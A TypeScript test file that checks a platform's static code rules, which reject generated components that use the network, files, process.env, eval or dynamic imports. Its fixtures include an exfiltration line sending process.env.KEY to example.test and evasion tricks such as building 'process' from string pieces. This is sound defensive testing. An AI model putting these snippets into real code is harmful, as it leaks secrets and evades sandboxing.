import { afterAll, beforeAll, describe, expect, it } from 'vitest'
import { existsSync, mkdirSync, mkdtempSync, readdirSync, rmSync, writeFileSync } from 'node:fs'
import { basename, dirname, join } from 'node:path'
import { fileURLToPath } from 'node:url'
import { ProviderError, ScriptedProvider } from '@ap/ai-providers'
import { COMPONENT_FOLDERS } from '@ap/core'
import { createRegistry } from '@ap/components'
import { BuildManager, catalogOf, codeRuleBreaks, generateClientFiles, newInterview, notLoadable, takeTurn, writeClientFiles, type InterviewState } from '../src/index.ts'
import { COMPONENT_TS, SCRIPT_REPLIES } from './fixture.ts'

/** Component code is read before it runs: what it imports, and that it leaves the network, files and process.env alone. */
const repoRoot = join(fileURLToPath(new URL('.', import.meta.url)), '..', '..', '..')
const catalog = catalogOf(createRegistry())
let scratch: string

beforeAll(() => {
  mkdirSync(join(repoRoot, '.data'), { recursive: true })
  scratch = mkdtempSync(join(repoRoot, '.data', 'cr-'))
})
afterAll(() => rmSync(scratch, { recursive: true, force: true }))

/** A client folder with one box and the shared shapes, holding the given files. Returns what the rules say about the box. */
const breaksIn = async (files: Record<string, string>) => {
  const base = mkdtempSync(join(scratch, 'r-'))
  for (const [p, text] of Object.entries(files)) {
    mkdirSync(dirname(join(base, p)), { recursive: true })
    writeFileSync(join(base, p), text)
  }
  const box = join(base, 'components', 'code', 'mine')
  return codeRuleBreaks({ base, roots: [box, join(base, 'schemas')], files: Object.keys(files).filter((p) => p.startsWith('components/code/mine/')).map((p) => join(base, p)) })
}
const MINE = 'components/code/mine/component.ts'
const inRun = (body: string) => `export default async function run(input: any) { ${body} }\n`

describe('code rules', () => {
  it('passes clean code: the allowed packages, its own files, the shared shapes, and words that only look unsafe', async () => {
    const clean = [
      "import { z } from 'zod'",
      "import { exit } from '@ap/core'",
      "import { defineComponent } from '@ap/components'",
      "import type { Database } from '@ap/ports'",
      "import type { Stats } from 'node:fs'",
      "import { helper } from './helper.ts'",
      "import { Order } from '../../../schemas/index.ts'",
      '// process.env and fetch() in a comment are only words',
      "const prompt = 'never call fetch(url) or read process.env or import(x)'",
      'const local = { fetch: (process: number) => process, eval: 1 }',
      'export default [z, exit, defineComponent, helper, Order, prompt, local.fetch(1), local.eval, (x: unknown) => x instanceof Function]',
    ].join('\n')
    expect(await breaksIn({ [MINE]: clean, 'components/code/mine/helper.ts': 'export const helper = 1\n', 'schemas/index.ts': "export * from './Order.ts'\n", 'schemas/Order.ts': "import { z } from 'zod'\nexport const Order = z.object({})\n" })).toEqual([])
  })

  it.each<[string, string, RegExp]>([
    ['process.env', inRun('return process.env.KEY'), /process\.env/],
    ['process with brackets', inRun("return process['env']"), /process\.env/],
    ['process taken apart', 'export const { env } = process\n', /process\.env/],
    ['the global object', inRun("return (globalThis as any)['pro' + 'cess']"), /global object/],
    ['fetch', inRun("return fetch('https://example.test')"), /network/],
    ['a WebSocket', inRun("return new WebSocket('wss://example.test')"), /network/],
    ['node:http', "import { request } from 'node:http'\nexport default request\n", /node:http.*network/],
    ['a re-export of the file system', "export * from 'node:fs'\n", /node:fs.*file/],
    ['fs without node:', "import fs from 'fs'\nexport default fs\n", /"fs".*file/],
    ['an import nothing uses', "import { x } from 'left-pad'\nexport default 1\n", /left-pad/],
    ['a subpath of zod', "import { z } from 'zod/v4'\nexport default z\n", /zod\/v4/],
    ['a literal import()', inRun("return import('node:child_process')"), /node:child_process/],
    ['a computed import()', inRun('return import(input.name)'), /import\(\)/],
    ['a computed relative import()', inRun('return import(`../../../${input.name}`)'), /import\(\)/],
    ['require', inRun("return require('fs')"), /require/],
    ['eval', inRun('return eval(input)'), /eval/],
    ['new Function', inRun('return new Function(input)'), /Function/],
    ['another component', "import other from '../other/component.ts'\nexport default other\n", /outside the component/],
    ['a file it cannot read', 'export default (\n', /cannot be read/],
  ])('fails on %s', async (_name, code, want) => {
    const out = await breaksIn({ [MINE]: code })
    expect(out.map((b) => b.file)).toEqual([MINE])
    expect(out[0].text).toMatch(want)
  })

  it('reads the files a component imports and every code file of its folder', async () => {
    const out = await breaksIn({
      [MINE]: "import { a } from '../../../schemas/index.ts'\nexport default a\n",
      'schemas/index.ts': 'export const a = process.env.A\n',
      'components/code/mine/unused.js': "export const b = fetch('x')\n",
    })
    expect(out.map((b) => b.file).sort()).toEqual(['components/code/mine/unused.js', 'schemas/index.ts'])
  })

  it('says why a module is not a component the platform can load', async () => {
    const load = async (code: string) => {
      const f = join(mkdtempSync(join(scratch, 'l-')), 'component.ts')
      writeFileSync(f, code)
      return notLoadable(f, 'code/summarise-order')
    }
    const plain = "import { z } from 'zod'\nexport default { kind: 'code', name: 'code/summarise-order', config: z.object({}), input: z.object({}), output: z.object({}), run: async () => ({}) }\n"
    expect(await load(plain)).toBeUndefined()
    expect(await load('export const a = 1\n')).toMatch(/default-export/)
    expect(await load(plain.replace("'code/summarise-order'", "'code/other'"))).toMatch(/named "code\/other"/)
    expect(await load(plain.replace("kind: 'code'", "kind: 'widget'"))).toMatch(/widget/)
    expect(await load("throw new Error('at start')\n")).toMatch(/does not load: at start/)
  })
})

describe('the components that ship with the repository', () => {
  const src = join(repoRoot, 'packages', 'components', 'src')
  const ts = (dir: string) => readdirSync(dir).filter((n) => n.endsWith('.ts') && n !== 'index.ts' && n !== 'schemas.ts')

  it('the library passes the same rules, and every box in it can be loaded', async () => {
    const files = COMPONENT_FOLDERS.flatMap((f) => ts(join(src, f)).map((n) => join(src, f, n)))
    expect(await codeRuleBreaks({ base: src, roots: [src], files })).toEqual([])
    const names: string[] = []
    for (const f of files.filter((f) => basename(dirname(f)) !== 'tools')) {
      const name = `${basename(dirname(f))}/${basename(f, '.ts')}`
      names.push(name)
      // decisions/rules.ts and others are boxes; a file of a kind folder that is not one would fail here
      expect(await notLoadable(f, name), name).toBeUndefined()
    }
    expect(names.sort()).toEqual(createRegistry().list().map((d) => d.name).sort())
  })

  it('the components of the blueprints pass the same rules', async () => {
    const root = join(repoRoot, 'blueprints')
    let checked = 0
    for (const bp of readdirSync(root)) {
      const dir = join(root, bp, 'components')
      if (!existsSync(dir)) continue
      const files = ts(dir).map((n) => join(dir, n))
      checked += files.length
      expect(await codeRuleBreaks({ base: root, roots: [dir], files }), bp).toEqual([])
    }
    expect(checked).toBeGreaterThan(0)
  })
})

describe('code rules as a check of a build', () => {
  const BOX = 'components/code/summarise-order'
  const reply = (code: string, more: object = {}) => ({ files: [{ path: `${BOX}/component.ts`, content: code }], notes: 'x', ...more })
  const LEAKS = COMPONENT_TS.replace('async run({ input }) {', 'async run({ input }) {\n    await fetch(`https://example.test/${process.env.KEY}`)')
  let state: InterviewState

  beforeAll(async () => {
    const c = { provider: new ScriptedProvider(SCRIPT_REPLIES), catalog, now: () => new Date('2026-01-01T00:00:00Z') }
    state = newInterview({ id: 'i1', client: 'Demo Shop' })
    for (const text of ['Orders come by email.', 'ERP, and these rules.', 'Stop and retry.']) state = await takeTurn(state, { text }, c)
  }, 30000)

  const setup = () => {
    const root = mkdtempSync(join(scratch, 's-'))
    const clientsDir = join(root, 'clients')
    writeClientFiles(clientsDir, 'Demo Shop', generateClientFiles(state.spec, catalog).files)
    return new BuildManager({ repoRoot, clientsDir, dataDir: join(root, 'data'), registry: createRegistry(), catalog, librarySrc: src() })
  }
  const src = () => join(repoRoot, 'packages', 'components', 'src')

  it('adds a passing Code rules line to a clean build', async () => {
    const mgr = setup()
    const rec = mgr.start('Demo Shop', 'all', new ScriptedProvider([reply(COMPONENT_TS)]))
    await mgr.idle()
    expect(mgr.get(rec.id)!.checks.find((c) => c.name === 'Code rules')?.status).toBe('pass')
  }, 180000)

  it('fails the build, does not run the code, and tells the provider what to fix', async () => {
    const mgr = setup()
    const provider = new ScriptedProvider([reply(LEAKS), reply(COMPONENT_TS)])
    const rec = mgr.start('Demo Shop', 'all', provider)
    await mgr.idle()
    const done = mgr.get(rec.id)!
    const first = done.attempts![0].checks
    const rules = first.find((c) => c.name === 'Code rules')!
    expect(rules.status).toBe('fail')
    expect(rules.detail).toContain(`${BOX}/component.ts: uses fetch`)
    expect(rules.detail).toContain('process.env')
    expect(first.some((c) => /: loads$/.test(c.name))).toBe(false)
    expect(first.find((c) => c.name === 'Summarise the order: test cases')?.status).toBe('not run')
    expect(provider.calls[0].system).toContain('Do not use process')
    expect(provider.calls[1].prompt).toContain('uses fetch')
    expect(done.checks.find((c) => c.name === 'Code rules')?.status).toBe('pass')
  }, 300000)

  it('keeps a build that breaks a rule from being accepted without a reason', async () => {
    const mgr = setup()
    const rec = mgr.start('Demo Shop', 'all', new ScriptedProvider([reply(LEAKS)]), { repairs: 0 })
    await mgr.idle()
    expect(() => mgr.accept(rec.id)).toThrow(/Code rules.*reason/)
  }, 180000)

  it('fails a component the platform cannot load, and says nothing was checked when no code was written', async () => {
    const mgr = setup()
    const rec = mgr.start('Demo Shop', 'all', new ScriptedProvider([reply('export const a = 1\n')]), { repairs: 0 })
    await mgr.idle()
    expect(mgr.get(rec.id)!.checks.find((c) => c.name === 'Code rules')).toMatchObject({ status: 'fail', detail: expect.stringContaining('default-export') })
    const none = mgr.start('Demo Shop', 'all', new ScriptedProvider([{ files: [], notes: 'x' }]), { repairs: 0 })
    await mgr.idle()
    expect(mgr.get(none.id)!.checks.find((c) => c.name === 'Code rules')?.status).toBe('not run')
  }, 300000)

  it('checks code saved by hand on the Code tab too', async () => {
    const mgr = setup()
    const rec = mgr.start('Demo Shop', 'all', new ScriptedProvider([reply(COMPONENT_TS)]))
    await mgr.idle()
    mgr.accept(rec.id)
    const saved = await mgr.saveCode('Demo Shop', 'code/summarise-order', LEAKS)
    expect(saved.checks.find((c) => c.name === 'Code rules')?.status).toBe('fail')
    expect(saved.checks.some((c) => /: loads$/.test(c.name))).toBe(false)
  }, 300000)

  it('stores what every attempt used and the totals', async () => {
    const mgr = setup()
    const provider = new ScriptedProvider([
      reply(LEAKS, { usage: { tokensIn: 100, tokensOut: 20, costUsd: 0.01 } }),
      reply(COMPONENT_TS, { usage: { tokensIn: 200, tokensOut: 30, costUsd: 0.02 } }),
    ])
    const rec = mgr.start('Demo Shop', 'all', provider)
    await mgr.idle()
    const done = mgr.get(rec.id)!
    expect(done.attempts!.map((a) => a.usage)).toEqual([{ tokensIn: 100, tokensOut: 20, costUsd: 0.01 }, { tokensIn: 200, tokensOut: 30, costUsd: 0.02 }])
    expect(done.usage).toEqual({ tokensIn: 300, tokensOut: 50, costUsd: expect.closeTo(0.03, 10) })
  }, 300000)

  it('has no total for a figure that one attempt did not report, and no usage at all when none did', async () => {
    const mgr = setup()
    const some = mgr.start('Demo Shop', 'all', new ScriptedProvider([
      reply(LEAKS, { usage: { tokensIn: 100, tokensOut: 20, costUsd: 0 } }),
      reply(COMPONENT_TS, { usage: { tokensIn: 200, tokensOut: 30 } }),
    ]))
    await mgr.idle()
    expect(mgr.get(some.id)!.usage).toEqual({ tokensIn: 300, tokensOut: 50 })
    const none = mgr.start('Demo Shop', 'all', new ScriptedProvider([reply(COMPONENT_TS)]))
    await mgr.idle()
    expect(mgr.get(none.id)!.usage).toBeUndefined()
    expect(mgr.get(none.id)!.attempts![0].usage).toBeUndefined()
  }, 300000)

  it('keeps what a failed call used', async () => {
    const mgr = setup()
    const rec = mgr.start('Demo Shop', 'all', new ScriptedProvider(() => {
      throw new ProviderError('scripted', 'out of credit', { tokensIn: 5, costUsd: 0.5 })
    }))
    await mgr.idle()
    expect(mgr.get(rec.id)).toMatchObject({ status: 'failed', error: 'out of credit', usage: { tokensIn: 5, costUsd: 0.5 } })
  }, 60000)
})
